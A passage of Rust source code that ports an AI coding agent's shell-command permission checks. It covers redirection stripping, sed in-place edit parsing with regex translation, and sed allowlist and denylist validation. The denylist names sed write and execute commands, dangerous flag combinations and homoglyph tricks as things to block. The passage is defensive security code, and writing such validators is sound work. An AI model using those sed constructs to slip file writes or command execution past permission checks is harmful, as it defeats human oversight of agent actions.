        }
        index += 1;
    }
    targets
}

#[cfg(test)]
mod shell_write_target_tests {
    use super::shell_write_targets;

    #[test]
    fn extracts_static_redirect_targets_and_rejects_dynamic_sinks() {
        assert_eq!(
            shell_write_targets("echo hi > out.txt 2>> logs/app.log"),
            ["out.txt", "logs/app.log"]
        );
        assert!(shell_write_targets("echo hi > $OUT").is_empty());
        assert!(shell_write_targets("echo hi > /dev/null").is_empty());
    }
}

/// `RegexParsedCommand_DEPRECATED.getPipeSegments`: the tree-sitter-free
/// fallback that joins each `|`-separated run with spaces.
#[allow(dead_code)] // PARK: awaiting wiring (TS->Rust migration)
pub fn regex_pipe_segments(command: &str) -> Vec<String> {
    let parts = split_command_with_operators(command);
    let mut segments: Vec<String> = Vec::new();
    let mut current: Vec<String> = Vec::new();
    for part in parts {
        if part == "|" {
            if !current.is_empty() {
                segments.push(current.join(" "));
                current.clear();
            }
        } else {
            current.push(part);
        }
    }
    if !current.is_empty() {
        segments.push(current.join(" "));
    }
    if segments.is_empty() {
        vec![command.to_string()]
    } else {
        segments
    }
}

/// `isCommandList`: every token is a word, glob, command-list separator or a
/// supported redirection — i.e. splitting the command is safe.
#[allow(dead_code)] // PARK: awaiting wiring (TS->Rust migration)
pub fn is_command_list(command: &str) -> bool {
    let salt = placeholder_salt_for(command);
    let single_quote_ph = format!("__SINGLE_QUOTE_{salt}__");
    let double_quote_ph = format!("__DOUBLE_QUOTE_{salt}__");
    let (processed_command, _heredocs) = extract_heredocs(command, &salt, false);
    let prepared = processed_command
        .replace('"', &format!("\"{double_quote_ph}"))
        .replace('\'', &format!("'{single_quote_ph}"));
    let Ok(tokens) = parse_shell_tokens(&prepared, &preserve_env) else {
        return false;
    };
    for (index, token) in tokens.iter().enumerate() {
        let next = tokens.get(index + 1);
        match token {
            ShellToken::Str(_) => {}
            ShellToken::Comment(_) => return false,
            ShellToken::Glob(_) => {}
            ShellToken::Op(op) => {
                if matches!(op.as_str(), "&&" | "||" | ";" | ";;" | "|") {
                    continue;
                }
                if op == ">&" {
                    if let Some(ShellToken::Str(next)) = next {
                        if matches!(js_trim(next), "0" | "1" | "2") {
                            continue;
                        }
                    }
                    return false;
                }
                if op == ">" || op == ">>" {
                    continue;
                }
                return false;
            }
        }
    }
    true
}

/// `isUnsafeCompoundCommand_DEPRECATED`: commands that split into several
/// parts but are not a plain command list must always prompt.
#[allow(dead_code)] // PARK: awaiting wiring (TS->Rust migration)
pub fn is_unsafe_compound_command_deprecated(command: &str) -> bool {
    let salt = placeholder_salt_for(command);
    let (processed_command, _heredocs) = extract_heredocs(command, &salt, false);
    if parse_shell_tokens(&processed_command, &preserve_env).is_err() {
        return true;
    }
    split_command_deprecated(command).len() > 1 && !is_command_list(command)
}

/// The redirection-strip loop plus final filtering from
/// `splitCommand_DEPRECATED`.
fn strip_redirections_and_control_operators(parts: Vec<String>) -> Vec<String> {
    let mut parts: Vec<Option<String>> = parts.into_iter().map(Some).collect();
    for i in 0..parts.len() {
        let Some(part) = parts[i].clone() else {
            continue;
        };
        if part != ">&" && part != ">" && part != ">>" {
            continue;
        }
        let prev_part = i
            .checked_sub(1)
            .and_then(|p| parts[p].as_deref())
            .map(|p| p.trim().to_string());
        let next_part = parts
            .get(i + 1)
            .and_then(|p| p.as_deref())
            .map(|p| p.trim().to_string());
        let after_next_part = parts
            .get(i + 2)
            .and_then(|p| p.as_deref())
            .map(|p| p.trim().to_string());
        let Some(next_part) = next_part else {
            continue;
        };

        // `/dev/null 2` style: split the merged FD suffix off the target when
        // the following part is another redirection operator.
        let next_chars: Vec<char> = next_part.chars().collect();
        let mut effective_next_part = next_part.clone();
        if (part == ">" || part == ">>")
            && next_chars.len() >= 3
            && next_chars[next_chars.len() - 2] == ' '
            && is_allowed_file_descriptor(&next_chars[next_chars.len() - 1].to_string())
            && matches!(
                after_next_part.as_deref(),
                Some(">") | Some(">>") | Some(">&")
            )
        {
            effective_next_part = next_chars[..next_chars.len() - 2].iter().collect();
        }

        let next_starts_with_amp_fd = next_part.starts_with('&')
            && next_part.len() > 1
            && is_allowed_file_descriptor(&next_part[1..]);
        let mut should_strip = false;
        let mut strip_third_token = false;
        if part == ">&" && is_allowed_file_descriptor(&next_part) {
            should_strip = true;
        } else if part == ">"
            && next_part == "&"
            && after_next_part
                .as_deref()
                .is_some_and(is_allowed_file_descriptor)
        {
            should_strip = true;
            strip_third_token = true;
        } else if part == ">" && next_starts_with_amp_fd {
            should_strip = true;
        } else if (part == ">" || part == ">>") && is_static_redirect_target(&effective_next_part) {
            should_strip = true;
        }

        if should_strip {
            // Remove a trailing file descriptor from the previous part
            // (`echo foo 2> file`), only when preceded by a space and not
            // consuming the whole part.
            if let Some(previous) = prev_part {
                let previous_chars: Vec<char> = previous.chars().collect();
                if previous_chars.len() >= 3
                    && is_allowed_file_descriptor(
                        &previous_chars[previous_chars.len() - 1].to_string(),
                    )
                    && previous_chars[previous_chars.len() - 2] == ' '
                {
                    if let Some(slot) = i.checked_sub(1) {
                        parts[slot] =
                            Some(previous_chars[..previous_chars.len() - 2].iter().collect());
                    }
                }
            }
            parts[i] = None;
            parts[i + 1] = None;
            if strip_third_token {
                if i + 2 < parts.len() {
                    parts[i + 2] = None;
                }
            }
        }
    }
    parts
        .into_iter()
        .flatten()
        .filter(|part| !part.is_empty())
        .filter(|part| !ALL_SUPPORTED_CONTROL_OPERATORS.contains(&part.as_str()))
        .collect()
}

// ============================================================================
// sed edit parsing — a pure port of `BashTool/sedEditParser.ts`.
// ============================================================================

/// `SedEditInfo` from `sedEditParser.ts`.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct SedEditInfo {
    /// The file path being edited.
    pub file_path: String,
    /// The search pattern (regex).
    pub pattern: String,
    /// The replacement string.
    pub replacement: String,
    /// Substitution flags (`g`, `i`, ...).
    pub flags: String,
    /// Whether `-E`/`-r` (extended regex) was given.
    pub extended_regex: bool,
}

/// `expr.trim()` with ECMAScript's whitespace set.
pub(crate) fn js_trim(text: &str) -> &str {
    text.trim_matches(is_js_whitespace)
}

/// The `^\s*sed\s+` prefix match; returns the slice after it.
fn strip_sed_prefix(command: &str) -> Option<&str> {
    let mut index = 0;
    for (offset, ch) in command.char_indices() {
        if is_js_whitespace(ch) {
            index = offset + ch.len_utf8();
        } else {
            break;
        }
    }
    let rest = &command[index..];
    if !rest.starts_with("sed") {
        return None;
    }
    let mut after = index + 3;
    let mut whitespace = 0;
    for (offset, ch) in command[after..].char_indices() {
        if is_js_whitespace(ch) {
            whitespace += 1;
            after += ch.len_utf8();
            let _ = offset;
        } else {
            break;
        }
    }
    if whitespace == 0 {
        return None;
    }
    Some(&command[after..])
}

/// `isSedInPlaceEdit`.
#[allow(dead_code)] // PARK: awaiting wiring (TS->Rust migration)
pub fn is_sed_in_place_edit(command: &str) -> bool {
    parse_sed_edit_command(command).is_some()
}

/// `parseSedEditCommand`: extracts the edit info of `sed -i 's/…/…/f' file`
/// commands, or `None` when the command is not a simple in-place edit.
pub fn parse_sed_edit_command(command: &str) -> Option<SedEditInfo> {
    let trimmed = js_trim(command);
    let without_sed = strip_sed_prefix(trimmed)?;
    let tokens = parse_shell_tokens(without_sed, &|_| None).ok()?;

    let mut args: Vec<String> = Vec::new();
    for token in tokens {
        match token {
            ShellToken::Str(text) => args.push(text),
            // Glob patterns are too complex for this simple parser.
            ShellToken::Glob(_) => return None,
            ShellToken::Op(_) | ShellToken::Comment(_) => {}
        }
    }

    let mut has_in_place_flag = false;
    let mut extended_regex = false;
    let mut expression: Option<String> = None;
    let mut file_path: Option<String> = None;
    let mut i = 0;
    while i < args.len() {
        let arg = args[i].clone();
        if arg == "-i" || arg == "--in-place" {
            has_in_place_flag = true;
            i += 1;
            // On macOS, `-i` takes a backup suffix (empty or starting with `.`).
            if i < args.len() {
                let next = &args[i];
                if !next.starts_with('-') && (next.is_empty() || next.starts_with('.')) {
                    i += 1;
                }
            }
            continue;
        }
        if arg.starts_with("-i") {
            has_in_place_flag = true;
            i += 1;
            continue;
        }
        if arg == "-E" || arg == "-r" || arg == "--regexp-extended" {
            extended_regex = true;
            i += 1;
            continue;
        }
        if arg == "-e" || arg == "--expression" {
            if i + 1 < args.len() {
                if expression.is_some() {
                    return None;
                }
                expression = Some(args[i + 1].clone());
                i += 2;
                continue;
            }
            return None;
        }
        if let Some(value) = arg.strip_prefix("--expression=") {
            if expression.is_some() {
                return None;
            }
            expression = Some(value.to_string());
            i += 1;
            continue;
        }
        if arg.starts_with('-') {
            // Unknown flag — not safe to parse.
            return None;
        }
        if expression.is_none() {
            expression = Some(arg);
        } else if file_path.is_none() {
            file_path = Some(arg);
        } else {
            return None;
        }
        i += 1;
    }

    let expression = expression.filter(|value| !value.is_empty())?;
    let file_path = file_path.filter(|value| !value.is_empty())?;
    if !has_in_place_flag {
        return None;
    }
    if !expression.starts_with("s/") {
        return None;
    }
    let rest: Vec<char> = expression.chars().skip(2).collect();
    let mut pattern = String::new();
    let mut replacement = String::new();
    let mut flags = String::new();
    #[derive(PartialEq)]
    enum State {
        Pattern,
        Replacement,
        Flags,
    }
    let mut state = State::Pattern;
    let mut j = 0;
    while j < rest.len() {
        let ch = rest[j];
        if ch == '\\' && j + 1 < rest.len() {
            let escaped: String = rest[j..j + 2].iter().collect();
            match state {
                State::Pattern => pattern.push_str(&escaped),
                State::Replacement => replacement.push_str(&escaped),
                State::Flags => flags.push_str(&escaped),
            }
            j += 2;
            continue;
        }
        if ch == '/' {
            match state {
                State::Pattern => state = State::Replacement,
                State::Replacement => state = State::Flags,
                // Extra delimiter in flags — unexpected.
                State::Flags => return None,
            }
            j += 1;
            continue;
        }
        match state {
            State::Pattern => pattern.push(ch),
            State::Replacement => replacement.push(ch),
            State::Flags => flags.push(ch),
        }
        j += 1;
    }
    if state != State::Flags {
        return None;
    }
    // Only safe substitution flags: g, p, i, I, m, M, 1-9.
    if !flags
        .chars()
        .all(|c| matches!(c, 'g' | 'p' | 'i' | 'm' | 'I' | 'M' | '1'..='9'))
    {
        return None;
    }
    Some(SedEditInfo {
        file_path,
        pattern,
        replacement,
        flags,
        extended_regex,
    })
}

/// BRE→ERE conversion from `applySedSubstitution`: in BRE, escaped
/// metacharacters are operators and bare ones are literal; JavaScript regexes
/// follow ERE, so the escaping is flipped.
#[allow(dead_code)] // PARK: awaiting wiring (TS->Rust migration)
fn bre_to_ere(pattern: &str) -> String {
    const BACKSLASH: &str = "\u{0}BACKSLASH\u{0}";
    const PLUS: &str = "\u{0}PLUS\u{0}";
    const QUESTION: &str = "\u{0}QUESTION\u{0}";
    const PIPE: &str = "\u{0}PIPE\u{0}";
    const LPAREN: &str = "\u{0}LPAREN\u{0}";
    const RPAREN: &str = "\u{0}RPAREN\u{0}";
    pattern
        .replace("\\\\", BACKSLASH)
        .replace("\\+", PLUS)
        .replace("\\?", QUESTION)
        .replace("\\|", PIPE)
        .replace("\\(", LPAREN)
        .replace("\\)", RPAREN)
        .replace('+', "\\+")
        .replace('?', "\\?")
        .replace('|', "\\|")
        .replace('(', "\\(")
        .replace(')', "\\)")
        .replace(BACKSLASH, "\\\\")
        .replace(PLUS, "+")
        .replace(QUESTION, "?")
        .replace(PIPE, "|")
        .replace(LPAREN, "(")
        .replace(RPAREN, ")")
}

/// Whitespace members of the ECMAScript `\s` class, as regex-class content.
#[allow(dead_code)] // PARK: awaiting wiring (TS->Rust migration)
const JS_SPACE_MEMBERS: &str =
    r"\t\n\x0B\f\r \x{a0}\x{1680}\x{2000}-\x{200a}\x{2028}\x{2029}\x{202f}\x{205f}\x{3000}\x{feff}";

/// Translate a JavaScript regex source into an equivalent Rust `regex` source
/// for the constructs `applySedSubstitution` can produce:
///
/// * ECMAScript `\w`/`\d`/`\s`/`\b` are ASCII/JS-exact (`(?-u:…)` plus an
///   explicit whitespace class), including inside character classes;
/// * identity escapes such as `\A` (a literal `A` in JavaScript) lose their
///   backslash instead of becoming Rust anchors;
/// * `\uXXXX` becomes `\u{XXXX}`;
/// * stray `{`/`}` (literal in JavaScript, errors in Rust) are escaped;
/// * `[` inside a class is escaped so POSIX classes keep their JS meaning.
///
/// Patterns using JavaScript-only features (backreferences, lookaround) do not
/// compile in Rust; `applySedSubstitution` then returns the content unchanged.
#[allow(dead_code)] // PARK: awaiting wiring (TS->Rust migration)
fn js_pattern_to_rust(pattern: &str) -> String {
    let chars: Vec<char> = pattern.chars().collect();
    let mut out = String::with_capacity(pattern.len());
    let mut i = 0;
    let mut in_class = false;
    while i < chars.len() {
        let ch = chars[i];
        if ch == '\\' {
            let next = chars.get(i + 1).copied();
            match next {
                None => {
                    out.push('\\');
                    i += 1;
                }
                Some('w' | 'W' | 'd' | 'D' | 'b' | 'B') => {
                    let letter = next.unwrap();
                    if in_class {
                        match letter {
                            'w' => out.push_str("A-Za-z0-9_"),
                            'd' => out.push_str("0-9"),
                            'b' => out.push_str(r"\x08"),
                            'B' => out.push('B'),
                            _ => {
                                out.push('\\');
                                out.push(letter);
                            }
                        }
                    } else {
                        match letter {
                            'b' | 'B' => {
                                out.push_str(if letter == 'b' {
                                    "(?-u:\\b)"
                                } else {
                                    "(?-u:\\B)"
                                });
                            }
                            _ => {
                                out.push_str("(?-u:\\");
                                out.push(letter);
                                out.push(')');
                            }
                        }
                    }
                    i += 2;
                }
                Some('s' | 'S') => {
                    let letter = next.unwrap();
                    if letter == 's' {
                        out.push('[');
                        out.push_str(if in_class { "" } else { "" });
                        out.push_str(JS_SPACE_MEMBERS);
                        out.push(']');
                    } else {
                        out.push_str("[^");
                        out.push_str(JS_SPACE_MEMBERS);
                        out.push(']');
                    }
                    i += 2;
                }
                Some('u') => {
                    // `\uXXXX` (4 hex digits) -> `\u{XXXX}`.
                    let hex: String = chars.get(i + 2..i + 6).unwrap_or(&[]).iter().collect();
                    if hex.len() == 4 && hex.chars().all(|c| c.is_ascii_hexdigit()) {
                        out.push_str(&format!("\\u{{{hex}}}"));
                        i += 6;
                    } else {
                        out.push('\\');
                        out.push('u');
                        i += 2;
                    }
                }
                Some('c') => {
                    // `\cX` control escape.
                    match chars.get(i + 2).copied() {
                        Some(letter) if letter.is_ascii_alphabetic() => {
                            let code = (letter.to_ascii_uppercase() as u8) % 32;
                            out.push_str(&format!("\\x{code:02x}"));
                            i += 3;
                        }
                        _ => {
                            out.push_str("\\c");
                            i += 2;
                        }
                    }
                }
                Some(letter)
                    if letter.is_ascii_alphabetic()
                        && !matches!(letter, 'f' | 'n' | 'r' | 't' | 'v' | 'x') =>
                {
                    // Identity escape: JavaScript yields the bare letter.
                    out.push(letter);
                    i += 2;
                }
                Some(digit) if in_class && digit.is_ascii_digit() => {
                    // Octal-ish escape inside a class.
                    if matches!(digit, '0'..='7') {
                        out.push_str(&format!("\\x0{digit}"));
                    } else {
                        out.push(digit);
                    }
                    i += 2;
                }
                Some(other) => {
                    out.push('\\');
                    out.push(other);
                    i += 2;
                }
            }
            continue;
        }
        if in_class {
            match ch {
                ']' => {
                    in_class = false;
                    out.push(']');
                }
                '[' => {
                    out.push_str("\\[");
                }
                c => out.push(c),
            }
            i += 1;
            continue;
        }
        match ch {
            '[' => {
                // JavaScript: `[]` is an empty class (never matches) and `[^]`
                // matches any character including a newline.
                if chars.get(i + 1) == Some(&']') {
                    out.push_str(r"[^\s\S]");
                    i += 2;
                    continue;
                }
                if chars.get(i + 1) == Some(&'^') && chars.get(i + 2) == Some(&']') {
                    out.push_str("(?s:.)");
                    i += 3;
                    continue;
                }
                in_class = true;
                out.push('[');
                i += 1;
                if chars.get(i) == Some(&'^') {
                    out.push('^');
                    i += 1;
                }
            }
            '{' => {
                // Keep valid quantifiers, escape stray braces (JS treats `{x}`
                // as a literal but a Rust regex fails to compile).
                match repetition_end(&chars, i) {
                    Some(end) => {
                        out.extend(chars[i..=end].iter());
                        i = end + 1;
                    }
                    None => {
                        out.push_str("\\{");
                        i += 1;
                    }
                }
            }
            '}' => {
                out.push_str("\\}");
                i += 1;
            }
            c => {
                out.push(c);
                i += 1;
            }
        }
    }
    out
}

/// The closing `}` index when `{` at `index` opens a valid `{n}`, `{n,}` or
/// `{n,m}` repetition.
#[allow(dead_code)] // PARK: awaiting wiring (TS->Rust migration)
fn repetition_end(chars: &[char], index: usize) -> Option<usize> {
    let mut i = index + 1;
    let digits_start = i;
    while i < chars.len() && chars[i].is_ascii_digit() {
        i += 1;
    }
    if i == digits_start {
        return None;
    }
    if chars.get(i) == Some(&'}') {
        return Some(i);
    }
    if chars.get(i) != Some(&',') {
        return None;
    }
    i += 1;
    while i < chars.len() && chars[i].is_ascii_digit() {
        i += 1;
    }
    (chars.get(i) == Some(&'}')).then_some(i)
}

/// ECMAScript `GetSubstitution` for `String.prototype.replace` with a string
/// replacement: `$$`, `$&`, ``$` ``, `$'`, `$n` are expanded; `$<name>` stays
/// literal because sed patterns never declare named groups.
#[allow(dead_code)] // PARK: awaiting wiring (TS->Rust migration)
fn expand_js_replacement(
    template: &str,
    haystack: &str,
    match_start: usize,
    match_end: usize,
    captures: Option<&regex::Captures<'_>>,
) -> String {
    let capture_count = captures.map_or(0, |caps| caps.len() - 1);
    let chars: Vec<char> = template.chars().collect();
    let mut out = String::with_capacity(template.len());
    let mut i = 0;
    while i < chars.len() {
        let ch = chars[i];
        if ch != '$' {
            out.push(ch);
            i += 1;
            continue;
        }
        match chars.get(i + 1).copied() {
            Some('$') => {
                out.push('$');
                i += 2;
            }
            Some('&') => {
                out.push_str(&haystack[match_start..match_end]);
                i += 2;
            }
            Some('`') => {
                out.push_str(&haystack[..match_start]);
                i += 2;
            }
            Some('\'') => {
                out.push_str(&haystack[match_end..]);
                i += 2;
            }
            Some(digit) if digit.is_ascii_digit() && digit != '0' => {
                let first = digit.to_digit(10).unwrap() as usize;
                let mut index = first;
                let mut consumed = 1;
                if let Some(second) = chars.get(i + 2).and_then(|c| c.to_digit(10)) {
                    let two = first * 10 + second as usize;
                    if two <= capture_count {
                        index = two;
                        consumed = 2;
                    }
                }
                if index <= capture_count {
                    if let Some(text) = captures.and_then(|caps| caps.get(index)) {
                        out.push_str(text.as_str());
                    }
                    i += 1 + consumed;
                } else {
                    out.push('$');
                    i += 1;
                }
            }
            _ => {
                out.push('$');
                i += 1;
            }
        }
    }
    out
}

/// `applySedSubstitution`: apply the parsed sed substitution to file content.
/// Deviations from the JS engine are documented on [`js_pattern_to_rust`];
/// patterns Rust cannot compile return the content unchanged, exactly like
/// JavaScript's `catch` path for invalid patterns.
#[allow(dead_code)] // PARK: awaiting wiring (TS->Rust migration)
pub fn apply_sed_substitution(content: &str, info: &SedEditInfo) -> String {
    let global = info.flags.contains('g');
    let case_insensitive = info.flags.contains('i') || info.flags.contains('I');
    let multi_line = info.flags.contains('m') || info.flags.contains('M');

    let pattern = info.pattern.replace("\\/", "/");
    let pattern = if info.extended_regex {
        pattern
    } else {
        bre_to_ere(&pattern)
    };
    let pattern = js_pattern_to_rust(&pattern);

    const ESCAPED_AMP: &str = "\u{0}ESCAPED_AMPERSAND\u{0}";
    let replacement = info
        .replacement
        .replace("\\/", "/")
        .replace("\\&", ESCAPED_AMP)
        .replace('&', "$&")
        .replace(ESCAPED_AMP, "&");

    let Ok(regex) = regex::RegexBuilder::new(&pattern)
        .case_insensitive(case_insensitive)
        .multi_line(multi_line)
        .build()
    else {
        return content.to_string();
    };
    let expand = |caps: &regex::Captures<'_>| {
        let whole = caps.get(0).expect("match always has group 0");
        expand_js_replacement(
            &replacement,
            content,
            whole.start(),
            whole.end(),
            Some(caps),
        )
    };
    if global {
        regex.replace_all(content, expand).into_owned()
    } else {
        regex.replacen(content, 1, expand).into_owned()
    }
}

// ============================================================================
// sed permission validation — a pure port of `BashTool/sedValidation.ts`.
// ============================================================================

/// `validateFlagsAgainstAllowlist`, including combined short flags (`-nE`).
fn validate_flags_against_allowlist(flags: &[String], allowed_flags: &[&str]) -> bool {
    for flag in flags {
        if flag.starts_with('-') && !flag.starts_with("--") && flag.chars().count() > 2 {
            for single in flag.chars().skip(1) {
                let candidate = format!("-{single}");
                if !allowed_flags.contains(&candidate.as_str()) {
                    return false;
                }
            }
        } else if !allowed_flags.contains(&flag.as_str()) {
            return false;
        }
    }
    true
}

/// Flags of a `sed` invocation: string args starting with `-`, minus `--`.
fn sed_flag_args(without_sed: &str) -> Option<Vec<String>> {
    let tokens = parse_shell_tokens(without_sed, &|_| None).ok()?;
    Some(
        tokens
            .into_iter()
            .filter_map(|token| match token {
                ShellToken::Str(text) if text.starts_with('-') && text != "--" => Some(text),
                _ => None,
            })
            .collect(),
    )
}

/// `isLinePrintingCommand`: `sed -n 'Np'` / `sed -n 'N,Mp'` allowlist.
pub fn is_line_printing_command(command: &str, expressions: &[String]) -> bool {
    let Some(without_sed) = strip_sed_prefix(command) else {
        return false;
    };
    let Some(flags) = sed_flag_args(without_sed) else {
        return false;
    };
    let allowed_flags = [
        "-n",
        "--quiet",
        "--silent",
        "-E",
        "--regexp-extended",
        "-r",
        "-z",
        "--zero-terminated",
        "--posix",
    ];
    if !validate_flags_against_allowlist(&flags, &allowed_flags) {
        return false;
    }
    let mut has_n_flag = false;
    for flag in &flags {
        if flag == "-n" || flag == "--quiet" || flag == "--silent" {
            has_n_flag = true;
            break;
        }
        if flag.starts_with('-') && !flag.starts_with("--") && flag.contains('n') {
            has_n_flag = true;
            break;
        }
    }
    if !has_n_flag {
        return false;
    }
    if expressions.is_empty() {
        return false;
    }
    for expression in expressions {
        for command_part in expression.split(';') {
            if !is_print_command(js_trim(command_part)) {
                return false;
            }
        }
    }
    true
}

/// `isPrintCommand`: the strict print allowlist `p`, `Np`, `N,Mp`.
pub fn is_print_command(cmd: &str) -> bool {
    if cmd.is_empty() {
        return false;
    }
    let rest = match cmd.strip_suffix('p') {
        Some(rest) => rest,
        None => return false,
    };
    if rest.is_empty() {
        return true;
    }
    match rest.split_once(',') {
        None => rest.chars().all(|c| c.is_ascii_digit()),
        Some((start, end)) => {
            !start.is_empty()
                && !end.is_empty()
                && start.chars().all(|c| c.is_ascii_digit())
                && end.chars().all(|c| c.is_ascii_digit())
        }
    }
}

/// `isSubstitutionCommand`: the strict `s/pattern/replacement/flags` allowlist.
fn is_substitution_command(
    command: &str,
    expressions: &[String],
    has_file_arguments: bool,
    allow_file_writes: bool,
) -> bool {
    if !allow_file_writes && has_file_arguments {
        return false;
    }
    let Some(without_sed) = strip_sed_prefix(command) else {
        return false;
    };
    let Some(flags) = sed_flag_args(without_sed) else {
        return false;
    };
    let mut allowed_flags = vec!["-E", "--regexp-extended", "-r", "--posix"];
    if allow_file_writes {
        allowed_flags.push("-i");
        allowed_flags.push("--in-place");
    }
    if !validate_flags_against_allowlist(&flags, &allowed_flags) {
        return false;
    }
    if expressions.len() != 1 {
        return false;
    }
    let expression = js_trim(&expressions[0]);
    if !expression.starts_with('s') {
        return false;
    }
    let Some(rest) = expression.strip_prefix("s/") else {
        return false;
    };
    // JavaScript `.` excludes these line terminators, so `^s\/(.*?)$` fails.
    if rest
        .chars()
        .any(|c| matches!(c, '\n' | '\r' | '\u{2028}' | '\u{2029}'))
    {
        return false;
    }
    let chars: Vec<char> = rest.chars().collect();
    let mut delimiter_count = 0;
    let mut last_delimiter = None;
    let mut i = 0;
    while i < chars.len() {
        if chars[i] == '\\' {
            i += 2;
            continue;
        }
        if chars[i] == '/' {
            delimiter_count += 1;
            last_delimiter = Some(i);
        }
        i += 1;
    }
    if delimiter_count != 2 {
        return false;
    }
    let expr_flags: String = chars[last_delimiter.unwrap() + 1..].iter().collect();
    // Only g, p, i, I, m, M and at most one digit 1-9.
    if expr_flags.chars().filter(|c| c.is_ascii_digit()).count() > 1 {
        return false;
    }
    if !expr_flags
        .chars()
        .all(|c| matches!(c, 'g' | 'p' | 'i' | 'm' | 'I' | 'M' | '1'..='9'))
    {
        return false;
    }
    true
}

/// `sedCommandIsAllowedByAllowlist`.
pub fn sed_command_is_allowed_by_allowlist(command: &str, allow_file_writes: bool) -> bool {
    let Ok(expressions) = extract_sed_expressions(command) else {
        return false;
    };
    let has_file_arguments = has_file_args(command);
    let (is_pattern1, is_pattern2) = if allow_file_writes {
        (
            false,
            is_substitution_command(command, &expressions, has_file_arguments, true),
        )
    } else {
        (
            is_line_printing_command(command, &expressions),
            is_substitution_command(command, &expressions, has_file_arguments, false),
        )
    };
    if !is_pattern1 && !is_pattern2 {
        return false;
    }
    // Pattern 2 does not allow semicolons; pattern 1 uses them as separators.
    if is_pattern2 && expressions.iter().any(|expr| expr.contains(';')) {
        return false;
    }
    // Defense in depth: even an allowlisted command must pass the denylist.
    for expression in &expressions {
        if contains_dangerous_operations(expression) {
            return false;
        }
    }
    true
}

/// `hasFileArgs`: does the sed command read files instead of stdin?
pub fn has_file_args(command: &str) -> bool {
    let Some(without_sed) = strip_sed_prefix(command) else {
        return false;
    };
    let Ok(tokens) = parse_shell_tokens(without_sed, &|_| None) else {
        return true;
    };
    let mut arg_count = 0;
    let mut has_e_flag = false;
    let mut i = 0;
    while i < tokens.len() {
        match &tokens[i] {
            ShellToken::Glob(_) => return true,
            ShellToken::Str(arg) => {
                if (arg == "-e" || arg == "--expression") && i + 1 < tokens.len() {
                    has_e_flag = true;
                    i += 2;
                    continue;
                }
                if arg.starts_with("--expression=") {
                    has_e_flag = true;
                    i += 1;
                    continue;
                }
                if arg.starts_with("-e=") {
                    has_e_flag = true;
                    i += 1;
                    continue;
                }
                if arg.starts_with('-') {
                    i += 1;
                    continue;
                }
                arg_count += 1;
                // With -e, every non-flag argument is a file.
                if has_e_flag {
                    return true;
                }
                if arg_count > 1 {
                    return true;
                }
            }
            ShellToken::Op(_) | ShellToken::Comment(_) => {}
        }
        i += 1;
    }
    false
}

/// `extractSedExpressions`: the sed expressions (quoted program text), with the
/// legacy error messages for malformed input and dangerous flag combinations.
pub fn extract_sed_expressions(command: &str) -> Result<Vec<String>, String> {
    let mut expressions = Vec::new();
    let Some(without_sed) = strip_sed_prefix(command) else {
        return Ok(expressions);
    };
    // Reject dangerous combined flags like -ew, -eW, -ee, -we.
    if has_dangerous_flag_combination(without_sed) {
        return Err("Dangerous flag combination detected".to_string());
    }
    let tokens = parse_shell_tokens(without_sed, &|_| None)
        .map_err(|error| format!("Malformed shell syntax: {error}"))?;
    let mut found_e_flag = false;
    let mut found_expression = false;
    let mut i = 0;
    while i < tokens.len() {
        let ShellToken::Str(arg) = &tokens[i] else {
            i += 1;
            continue;
        };
        if (arg == "-e" || arg == "--expression") && i + 1 < tokens.len() {
            found_e_flag = true;
            if let ShellToken::Str(next) = &tokens[i + 1] {
                expressions.push(next.clone());
                i += 1;
            }
            i += 1;
            continue;
        }
        if let Some(value) = arg.strip_prefix("--expression=") {
            found_e_flag = true;
            expressions.push(value.to_string());
            i += 1;
            continue;
        }
        if let Some(value) = arg.strip_prefix("-e=") {
            found_e_flag = true;
            expressions.push(value.to_string());
            i += 1;
            continue;
        }
        if arg.starts_with('-') {
            i += 1;
            continue;
        }
        // Without -e flags, the first non-flag argument is the expression.
        if !found_e_flag && !found_expression {
            expressions.push(arg.clone());
            found_expression = true;
            i += 1;
            continue;
        }
        break;
    }
    Ok(expressions)
}

/// `/-e[wWe]/` or `/-w[eE]/` in the raw argument text.
fn has_dangerous_flag_combination(text: &str) -> bool {
    let chars: Vec<char> = text.chars().collect();
    let mut i = 0;
    while i + 2 < chars.len() {
        if chars[i] == '-' {
            let second = chars[i + 1];
            let third = chars[i + 2];
            if (second == 'e' && matches!(third, 'w' | 'W' | 'e'))
                || (second == 'w' && matches!(third, 'e' | 'E'))
            {
                return true;
            }
        }
        i += 1;
    }
    false
}

fn compile(pattern: &str) -> regex::Regex {
    regex::Regex::new(pattern).expect("static denylist pattern")
}

/// `containsDangerousOperations`: the sed denylist.
pub fn contains_dangerous_operations(expression: &str) -> bool {
    let cmd = js_trim(expression);
    if cmd.is_empty() {
        return false;
    }
    // Non-ASCII characters (homoglyphs, combining marks, ...).
    if cmd.chars().any(|c| !matches!(c, '\u{1}'..='\u{7f}')) {
        return true;
    }
    // Curly braces (blocks).
    if cmd.contains('{') || cmd.contains('}') {
        return true;
    }
    if cmd.contains('\n') {
        return true;
    }
    // Comments: `#` unless it directly follows the `s` command.
    if let Some(hash_index) = cmd.find('#') {
        if !(hash_index > 0 && cmd[..hash_index].ends_with('s')) {
            return true;
        }
    }
    // Negation operator.
    if cmd.starts_with('!') || compile(r"[/\d$]!").is_match(cmd) {
        return true;
    }
    // GNU step addresses (digit~digit, ,~digit, $~digit).
    if compile(r"\d\s*~\s*\d|,\s*~\s*\d|\$\s*~\s*\d").is_match(cmd) {
        return true;
    }
    if cmd.starts_with(',') {
        return true;
    }
    if compile(r",\s*[+-]").is_match(cmd) {
        return true;
    }
    // Backslash tricks.
    if cmd.contains("s\\") || compile(r"\\[|#%@]").is_match(cmd) {
        return true;
    }
    if compile(r"\\/.*[wW]").is_match(cmd) {
        return true;
    }
    // `/pattern w file`-style malformed commands.
    if compile(r"/[^/]*\s+[wWeE]").is_match(cmd) {
        return true;
    }
    // Malformed substitution commands (`s/foo`, `s/foo/bar//w`).
    if cmd.starts_with("s/") && !compile(r"^s/[^/]*/[^/]*/[^/]*$").is_match(cmd) {
        return true;
    }
    // Paranoid: `s…` ending in a dangerous char that is not a proper substitution.
    if cmd.starts_with("s.")
        && cmd
            .chars()
            .next_back()
            .is_some_and(|c| matches!(c, 'w' | 'W' | 'e' | 'E'))
    {
        let chars: Vec<char> = cmd.chars().collect();
        let mut proper = false;
        if chars.len() >= 4 {
            let delim = chars[1];
            if delim != '\\' && delim != '\n' {
                // `^s([^\\\n]).*?\1.*?\1[^wWeE]*$` — the third delimiter
